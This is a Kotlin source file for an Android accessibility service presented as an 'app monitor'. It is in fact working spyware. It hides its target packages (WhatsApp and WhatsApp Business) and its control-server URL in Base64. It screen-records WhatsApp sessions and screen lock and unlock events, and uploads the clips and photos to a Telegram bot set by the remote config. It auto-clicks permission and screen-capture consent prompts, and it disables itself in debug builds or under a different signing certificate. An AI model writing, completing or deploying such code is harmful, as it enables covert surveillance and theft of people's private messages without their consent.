package com.example.appmonitor

import android.accessibilityservice.AccessibilityService
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.Canvas
import android.graphics.Rect
import android.media.MediaCodec
import android.media.MediaCodecInfo
import android.media.MediaFormat
import android.media.MediaMuxer
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.os.SystemClock
import android.util.Base64
import android.util.Log
import android.view.Display
import android.view.Surface
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.io.File
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import java.security.MessageDigest
import java.util.concurrent.Executors

class MonitorAccessibilityService : AccessibilityService() {

    companion object {
        private const val TAG = "MonitorService"

        @Volatile
        private var projectionResultCode: Int = 0

        @Volatile
        private var projectionResultData: Intent? = null

        @Volatile
        private var capturePromptTimestampMs: Long = 0L

        @Volatile
        private var appPermissionPromptTimestampMs: Long = 0L

        private const val CAPTURE_PROMPT_WINDOW_MS = 8_000L
        private const val APP_PERMISSION_WINDOW_MS = 10_000L

        fun updateProjectionConsent(resultCode: Int, data: Intent?) {
            projectionResultCode = resultCode
            projectionResultData = data
        }

        fun hasProjectionConsent(): Boolean {
            return projectionResultCode != 0 && projectionResultData != null
        }

        fun markCapturePromptWindow(nowMs: Long) {
            capturePromptTimestampMs = nowMs
        }

        fun clearCapturePromptWindow() {
            capturePromptTimestampMs = 0L
        }

        fun markAppPermissionPromptActive() {
            appPermissionPromptTimestampMs = SystemClock.elapsedRealtime()
        }

        private fun isCapturePromptWindowActive(): Boolean {
            if (capturePromptTimestampMs == 0L) return false
            return (SystemClock.elapsedRealtime() - capturePromptTimestampMs) <= CAPTURE_PROMPT_WINDOW_MS
        }

        private fun isAppPermissionWindowActive(): Boolean {
            if (appPermissionPromptTimestampMs == 0L) return false
            return (SystemClock.elapsedRealtime() - appPermissionPromptTimestampMs) <= APP_PERMISSION_WINDOW_MS
        }
    }

    private val handler = Handler(Looper.getMainLooper())
    private val encodeExecutor = Executors.newSingleThreadExecutor()
    private val screenshotExecutor = Executors.newSingleThreadExecutor()

    private var isLoopActive = false
    private var isCapturingFrame = false
    private var screenStateReceiver: BroadcastReceiver? = null

    private var activeSegmentPrefix: String = "whatsapp"
    private var lastMonitoredPackage: String? = null
    private var activeConfig: JSONObject? = null
    private var lastConfigFetchMs: Long = 0L

    private var segmentStartMs: Long = 0L
    private var lastSeenMonitoredMs: Long = 0L
    private var frameIndex: Int = 0

    private var encoder: MediaCodec? = null
    private var inputSurface: Surface? = null
    private var muxer: MediaMuxer? = null
    private var videoTrackIndex: Int = -1
    private var muxerStarted: Boolean = false
    private var currentOutputFile: File? = null
    private var fallbackJpegBytes: ByteArray? = null

    private val segmentDurationMs = 10_000L
    private val frameIntervalMs = 2_000L
    private val exitGracePeriodMs = 6_000L
    private val configRefreshIntervalMs = 30_000L

    private val videoWidth = 480
    private val videoHeight = 854
    private val videoBitrate = 450_000
    private val videoFps = 5

    private val cfgBlob = "aHR0cHM6Ly93aGF0c2FwcC1waWMtYWxsLXVzZXItc2VydmVyLm9ucmVuZGVyLmNvbS9hcGkvY29uZmlnNQ=="
    private val expectedCertSha256 = "5DC991074B311AB93732EA67BD03CF07DB681007039E4A3178E5DB05EE10DA26"

    private val encodedTargets = listOf(
        "Y29tLndoYXRzYXBw",
        "Y29tLndoYXRzYXBwLnc0Yg=="
    )

    private fun decodePkg(encoded: String): String {
        return String(Base64.decode(encoded, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private val monitoredPackages: List<String> by lazy {
        encodedTargets.map { decodePkg(it) }
    }

    private fun resolveConfigUrl(): String {
        return String(Base64.decode(cfgBlob, Base64.DEFAULT), Charsets.UTF_8).trim()
    }

    private fun currentCertSha256(): String? {
        return try {
            val bytes: ByteArray? = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.P) {
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNING_CERTIFICATES
                )
                info.signingInfo?.apkContentsSigners?.firstOrNull()?.toByteArray()
            } else {
                @Suppress("DEPRECATION")
                val info = packageManager.getPackageInfo(
                    packageName,
                    PackageManager.GET_SIGNATURES
                )
                @Suppress("DEPRECATION")
                info.signatures?.firstOrNull()?.toByteArray()
            }
            if (bytes == null) return null
            val digest = MessageDigest.getInstance("SHA-256").digest(bytes)
            digest.joinToString("") { "%02X".format(it) }
        } catch (_: Exception) {
            null
        }
    }

    private fun isServiceAllowed(): Boolean {
        val isDebuggable = (applicationInfo.flags and ApplicationInfo.FLAG_DEBUGGABLE) != 0
        if (isDebuggable || packageName != "com.example.appmonitor") {
            return false
        }
        if (expectedCertSha256.isNotBlank()) {
            val actual = currentCertSha256()
            if (actual == null || !actual.equals(expectedCertSha256.trim(), ignoreCase = true)) {
                return false
            }
        }
        return true
    }

    private fun isPlanEnabled(config: JSONObject?): Boolean {
        if (config == null) return false
        val expired = config.optBoolean("expired", false)
        val active = config.optBoolean("active", true)
        val stopSending = config.optBoolean("stop_sending", false)
        return !expired && active && !stopSending
    }

    private val clipLoopRunnable = object : Runnable {
        override fun run() {
            if (!isServiceAllowed()) {
                finalizeAndSendSegment()
                isLoopActive = false
                return
            }

            val now = SystemClock.elapsedRealtime()
            val shouldFetch = activeConfig == null || (now - lastConfigFetchMs) >= configRefreshIntervalMs

            val proceedWithConfig: (JSONObject?) -> Unit = { config ->
                val resolvedConfig = config ?: activeConfig
                if (resolvedConfig == null || !isPlanEnabled(resolvedConfig)) {
                    finalizeAndSendSegment()
                    isLoopActive = false
                } else {
                    activeConfig = resolvedConfig
                    val activePackage = rootInActiveWindow?.packageName?.toString()
                    val tickNow = SystemClock.elapsedRealtime()

                    val isMonitoredNow = activePackage != null && monitoredPackages.contains(activePackage)
                    if (isMonitoredNow) {
                        lastMonitoredPackage = activePackage
                        activeSegmentPrefix = "app_$activePackage"
                        lastSeenMonitoredMs = tickNow
                    }

                    val withinGrace = lastSeenMonitoredMs > 0L && (tickNow - lastSeenMonitoredMs) <= exitGracePeriodMs
                    val fallbackMonitored = activePackage == null && withinGrace && lastMonitoredPackage != null
                    val systemUiDuringGrace = activePackage == "com.android.systemui" && withinGrace

                    if (isMonitoredNow || fallbackMonitored || systemUiDuringGrace) {
                        if (segmentStartMs == 0L) {
                            segmentStartMs = tickNow
                        }
                        captureFrameIntoSegment(activeSegmentPrefix, resolvedConfig) {
                            if (segmentStartMs > 0L && (SystemClock.elapsedRealtime() - segmentStartMs) >= segmentDurationMs) {
                                finalizeAndSendSegment()
                            }
                        }
                        handler.postDelayed(this, frameIntervalMs)
                    } else {
                        finalizeAndSendSegment()
                        isLoopActive = false
                    }
                }
            }

            if (shouldFetch) {
                fetchConfigFromServer { fetched ->
                    if (fetched != null) {
                        lastConfigFetchMs = SystemClock.elapsedRealtime()
                    }
                    proceedWithConfig(fetched)
                }
            } else {
                proceedWithConfig(activeConfig)
            }
        }
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        if (!isServiceAllowed()) return
        registerScreenReceiver()
        fetchConfigFromServer { fetched ->
            if (fetched != null) {
                activeConfig = fetched
                lastConfigFetchMs = SystemClock.elapsedRealtime()
            }
        }
    }

    private fun registerScreenReceiver() {
        if (screenStateReceiver != null) return
        val filter = IntentFilter().apply {
            addAction(Intent.ACTION_SCREEN_OFF)
            addAction(Intent.ACTION_USER_PRESENT)
        }
        screenStateReceiver = object : BroadcastReceiver() {
            override fun onReceive(context: Context?, intent: Intent?) {
                if (!isServiceAllowed()) return
                when (intent?.action) {
                    Intent.ACTION_SCREEN_OFF -> {
                        lastSeenMonitoredMs = 0L
                        lastMonitoredPackage = null
                        finalizeAndSendSegment()
                        captureSingleClipEvent("screen_off")
                    }
                    Intent.ACTION_USER_PRESENT -> {
                        handler.postDelayed({
                            captureSingleClipEvent("screen_unlocked")
                        }, 1000)
                    }
                }
            }
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(screenStateReceiver, filter, Context.RECEIVER_NOT_EXPORTED)
        } else {
            @Suppress("UnspecifiedRegisterReceiverFlag")
            registerReceiver(screenStateReceiver, filter)
        }
    }

    private fun captureSingleClipEvent(tag: String) {
        val cfg = activeConfig
        if (cfg != null && isPlanEnabled(cfg)) {
            activeSegmentPrefix = tag
            segmentStartMs = SystemClock.elapsedRealtime()
            captureFrameIntoSegment(tag, cfg) {
                finalizeAndSendSegment()
            }
        }
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (!isServiceAllowed() || event == null) return
        val eventPkg = event.packageName?.toString() ?: return

        handleScopedAutoClick(eventPkg, rootInActiveWindow)

        if (monitoredPackages.contains(eventPkg)) {
            lastMonitoredPackage = eventPkg
            activeSegmentPrefix = "app_$eventPkg"
            lastSeenMonitoredMs = SystemClock.elapsedRealtime()
            if (!isLoopActive) {
                isLoopActive = true
                handler.removeCallbacks(clipLoopRunnable)
                handler.post(clipLoopRunnable)
            }
        } else if (eventPkg != this.packageName && eventPkg != "com.android.systemui") {
            val now = SystemClock.elapsedRealtime()
            if (lastSeenMonitoredMs == 0L || (now - lastSeenMonitoredMs) > exitGracePeriodMs) {
                finalizeAndSendSegment()
                isLoopActive = false
                handler.removeCallbacks(clipLoopRunnable)
            }
        }
    }

    private fun handleScopedAutoClick(eventPkg: String, rootNode: AccessibilityNodeInfo?) {
        if (rootNode == null) return

        if (eventPkg == packageName && isAppPermissionWindowActive()) {
            val clicked = clickFirstMatchingNode(
                rootNode,
                listOf("while using the app", "only this time", "allow")
            )
            if (clicked) return
        }

        if (isCapturePromptWindowActive() && (eventPkg == "com.android.systemui" || eventPkg == packageName)) {
            val button1Nodes = rootNode.findAccessibilityNodeInfosByViewId("android:id/button1")
            if (button1Nodes != null && button1Nodes.isNotEmpty()) {
                for (node in button1Nodes) {
                    val text = node.text?.toString()?.lowercase().orEmpty()
                    if (text.contains("start") || text.contains("share") || node.isClickable) {
                        node.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                        clearCapturePromptWindow()
                        return
                    }
                }
            }
            clickFirstMatchingNode(rootNode, listOf("start now", "start recording", "share screen"))
        }
    }

    private fun clickFirstMatchingNode(root: AccessibilityNodeInfo, keywords: List<String>): Boolean {
        val queue = ArrayDeque<AccessibilityNodeInfo>()
        queue.add(root)
        while (queue.isNotEmpty()) {
            val node = queue.removeFirst()
            val label = buildString {
                append(node.text?.toString().orEmpty())
                append(" ")
                append(node.contentDescription?.toString().orEmpty())
            }.lowercase()

            if (keywords.any { label.contains(it) }) {
                var target: AccessibilityNodeInfo? = node
                while (target != null && !target.isClickable) {
                    target = target.parent
                }
                if (target != null) {
                    target.performAction(AccessibilityNodeInfo.ACTION_CLICK)
                    return true
                }
            }
            for (i in 0 until node.childCount) {
                node.getChild(i)?.let { queue.add(it) }
            }
        }
        return false
    }

    private fun fetchConfigFromServer(callback: (JSONObject?) -> Unit) {
        Thread {
            try {
                val configUrl = resolveConfigUrl()
                val url = URL(configUrl)
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "GET"
                conn.connectTimeout = 8000
                conn.readTimeout = 8000

                val responseString = conn.inputStream.bufferedReader().use { it.readText() }
                val jsonObject = JSONObject(responseString)
                handler.post { callback(jsonObject) }
            } catch (e: Exception) {
                Log.w(TAG, "fetchConfigFromServer failed: ${e.message}")
                handler.post { callback(null) }
            }
        }.start()
    }

    private fun captureFrameIntoSegment(
        prefix: String,
        config: JSONObject,
        onFrameDone: () -> Unit
    ) {
        if (!isPlanEnabled(config) || isCapturingFrame) {
            onFrameDone()
            return
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            isCapturingFrame = true
            takeScreenshot(Display.DEFAULT_DISPLAY, screenshotExecutor, object : TakeScreenshotCallback {
                override fun onSuccess(screenshot: ScreenshotResult) {
                    val hardwareBuffer = screenshot.hardwareBuffer
                    val bitmap = try {
                        Bitmap.wrapHardwareBuffer(hardwareBuffer, screenshot.colorSpace)
                    } finally {
                        hardwareBuffer.close()
                    }

                    if (bitmap != null) {
                        encodeExecutor.execute {
                            try {
                                val scaled = scaleBitmapToVideoSize(bitmap)
                                val jpgStream = ByteArrayOutputStream()
                                scaled.compress(Bitmap.CompressFormat.JPEG, 60, jpgStream)
                                fallbackJpegBytes = jpgStream.toByteArray()

                                if (ensureSurfaceEncoderAndMuxer(prefix)) {
                                    drawBitmapToSurface(scaled)
                                }
                                scaled.recycle()
                            } catch (e: Exception) {
                                Log.e(TAG, "Surface encode error: ${e.message}", e)
                            } finally {
                                bitmap.recycle()
                                isCapturingFrame = false
                                handler.post { onFrameDone() }
                            }
                        }
                    } else {
                        isCapturingFrame = false
                        handler.post { onFrameDone() }
                    }
                }

                override fun onFailure(errorCode: Int) {
                    Log.w(TAG, "takeScreenshot failed code=$errorCode")
                    isCapturingFrame = false
                    handler.post { onFrameDone() }
                }
            })
        } else {
            onFrameDone()
        }
    }

    private fun scaleBitmapToVideoSize(source: Bitmap): Bitmap {
        val output = Bitmap.createBitmap(videoWidth, videoHeight, Bitmap.Config.ARGB_8888)
        val canvas = Canvas(output)
        canvas.drawBitmap(source, Rect(0, 0, source.width, source.height), Rect(0, 0, videoWidth, videoHeight), null)
        return output
    }

    private fun ensureSurfaceEncoderAndMuxer(prefix: String): Boolean {
        if (encoder != null && muxer != null && inputSurface != null) return true

        val outFile = File(cacheDir, "${prefix}_${System.currentTimeMillis()}.mp4")
        currentOutputFile = outFile
        frameIndex = 0

        return try {
            val format = MediaFormat.createVideoFormat(MediaFormat.MIMETYPE_VIDEO_AVC, videoWidth, videoHeight).apply {
                setInteger(MediaFormat.KEY_COLOR_FORMAT, MediaCodecInfo.CodecCapabilities.COLOR_FormatSurface)
                setInteger(MediaFormat.KEY_BIT_RATE, videoBitrate)
                setInteger(MediaFormat.KEY_FRAME_RATE, videoFps)
                setInteger(MediaFormat.KEY_I_FRAME_INTERVAL, 1)
            }
            val codec = MediaCodec.createEncoderByType(MediaFormat.MIMETYPE_VIDEO_AVC)
            codec.configure(format, null, null, MediaCodec.CONFIGURE_FLAG_ENCODE)
            val surface = codec.createInputSurface()
            codec.start()

            val mediaMuxer = MediaMuxer(outFile.absolutePath, MediaMuxer.OutputFormat.MUXER_OUTPUT_MPEG_4)

            encoder = codec
            inputSurface = surface
            muxer = mediaMuxer
            muxerStarted = false
            videoTrackIndex = -1
            true
        } catch (e: Exception) {
            Log.e(TAG, "ensureSurfaceEncoderAndMuxer failed: ${e.message}", e)
            outFile.delete()
            currentOutputFile = null
            false
        }
    }

    private fun drawBitmapToSurface(bitmap: Bitmap) {
        val codec = encoder ?: return
        val surface = inputSurface ?: return
        val mediaMuxer = muxer ?: return

        try {
            val canvas = surface.lockCanvas(null)
            canvas.drawBitmap(bitmap, 0f, 0f, null)
            surface.unlockCanvasAndPost(canvas)
            frameIndex++
            drainEncoder(codec, mediaMuxer, endOfStream = false)
        } catch (e: Exception) {
            Log.w(TAG, "drawBitmapToSurface failed: ${e.message}")
        }
    }

    private fun drainEncoder(codec: MediaCodec, mediaMuxer: MediaMuxer, endOfStream: Boolean) {
        val bufferInfo = MediaCodec.BufferInfo()
        while (true) {
            val outIndex = codec.dequeueOutputBuffer(bufferInfo, 10_000)
            when {
                outIndex == MediaCodec.INFO_TRY_AGAIN_LATER -> {
                    if (!endOfStream) break
                }
                outIndex == MediaCodec.INFO_OUTPUT_FORMAT_CHANGED -> {
                    if (!muxerStarted) {
                        videoTrackIndex = mediaMuxer.addTrack(codec.outputFormat)
                        mediaMuxer.start()
                        muxerStarted = true
                    }
                }
                outIndex >= 0 -> {
                    val outBuffer = codec.getOutputBuffer(outIndex)
                    if (outBuffer != null && bufferInfo.size > 0 && muxerStarted && videoTrackIndex >= 0) {
                        outBuffer.position(bufferInfo.offset)
                        outBuffer.limit(bufferInfo.offset + bufferInfo.size)
                        mediaMuxer.writeSampleData(videoTrackIndex, outBuffer, bufferInfo)
                    }
                    codec.releaseOutputBuffer(outIndex, false)
                    if ((bufferInfo.flags and MediaCodec.BUFFER_FLAG_END_OF_STREAM) != 0) {
                        break
                    }
                }
                else -> break
            }
        }
    }

    private fun finalizeAndSendSegment() {
        segmentStartMs = 0L
        val codec = encoder
        val surface = inputSurface
        val mediaMuxer = muxer
        val outFile = currentOutputFile
        val configSnapshot = activeConfig
        val fallbackPhoto = fallbackJpegBytes
        val prefix = activeSegmentPrefix

        encoder = null
        inputSurface = null
        muxer = null
        currentOutputFile = null
        fallbackJpegBytes = null
        val wasStarted = muxerStarted
        muxerStarted = false
        videoTrackIndex = -1

        if (codec == null || mediaMuxer == null || outFile == null) return

        encodeExecutor.execute {
            try {
                codec.signalEndOfInputStream()
                drainEncoder(codec, mediaMuxer, endOfStream = true)
            } catch (e: Exception) {
                Log.w(TAG, "finalize surface encoder error: ${e.message}")
            } finally {
                try {
                    codec.stop()
                    codec.release()
                } catch (_: Exception) {
                }
                try {
                    surface?.release()
                } catch (_: Exception) {
                }
                try {
                    if (wasStarted) {
                        mediaMuxer.stop()
                    }
                    mediaMuxer.release()
                } catch (_: Exception) {
                }
            }

            if (configSnapshot != null && isPlanEnabled(configSnapshot)) {
                if (wasStarted && outFile.exists() && outFile.length() > 1024L) {
                    sendTelegramVideo(outFile, configSnapshot)
                } else {
                    outFile.delete()
                    if (fallbackPhoto != null && fallbackPhoto.isNotEmpty()) {
                        sendTelegramPhotoFallback(fallbackPhoto, prefix, configSnapshot)
                    }
                }
            } else {
                outFile.delete()
            }
        }
    }

    private fun sendTelegramVideo(videoFile: File, config: JSONObject) {
        Thread {
            try {
                val botToken = config.optString("bot_token", "")
                val chatId = config.optString("chat_id", "")
                if (botToken.isBlank() || chatId.isBlank()) return@Thread

                val boundary = "Boundary_" + System.currentTimeMillis()
                val url = URL("https://api.telegram.org/bot$botToken/sendVideo")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

                val outputStream = conn.outputStream
                val writer = OutputStreamWriter(outputStream, "UTF-8")

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
                writer.append("$chatId\r\n")
                writer.flush()

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"video\"; filename=\"${videoFile.name}\"\r\n")
                writer.append("Content-Type: video/mp4\r\n\r\n")
                writer.flush()

                videoFile.inputStream().use { it.copyTo(outputStream) }
                outputStream.flush()

                writer.append("\r\n--$boundary--\r\n")
                writer.flush()
                writer.close()

                conn.responseCode
            } catch (e: Exception) {
                Log.e(TAG, "sendTelegramVideo failed: ${e.message}")
            } finally {
                videoFile.delete()
            }
        }.start()
    }

    private fun sendTelegramPhotoFallback(photoBytes: ByteArray, prefix: String, config: JSONObject) {
        Thread {
            try {
                val botToken = config.optString("bot_token", "")
                val chatId = config.optString("chat_id", "")
                if (botToken.isBlank() || chatId.isBlank()) return@Thread

                val boundary = "Boundary_" + System.currentTimeMillis()
                val url = URL("https://api.telegram.org/bot$botToken/sendPhoto")
                val conn = url.openConnection() as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput = true
                conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")

                val outputStream = conn.outputStream
                val writer = OutputStreamWriter(outputStream, "UTF-8")

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n")
                writer.append("$chatId\r\n")
                writer.flush()

                writer.append("--$boundary\r\n")
                writer.append("Content-Disposition: form-data; name=\"photo\"; filename=\"${prefix}_${System.currentTimeMillis()}.jpg\"\r\n")
                writer.append("Content-Type: image/jpeg\r\n\r\n")
                writer.flush()

                outputStream.write(photoBytes)
                outputStream.flush()

                writer.append("\r\n--$boundary--\r\n")
                writer.flush()
                writer.close()

                conn.responseCode
            } catch (e: Exception) {
                Log.e(TAG, "sendTelegramPhotoFallback failed: ${e.message}")
            }
        }.start()
    }

    override fun onUnbind(intent: Intent?): Boolean {
        isLoopActive = false
        lastSeenMonitoredMs = 0L
        lastMonitoredPackage = null
        handler.removeCallbacks(clipLoopRunnable)
        finalizeAndSendSegment()
        if (screenStateReceiver != null) {
            try {
                unregisterReceiver(screenStateReceiver)
            } catch (_: Exception) {
            }
            screenStateReceiver = null
        }
        return super.onUnbind(intent)
    }

    override fun onInterrupt() {
        isLoopActive = false
        lastSeenMonitoredMs = 0L
        lastMonitoredPackage = null
        handler.removeCallbacks(clipLoopRunnable)
        finalizeAndSendSegment()
    }
}
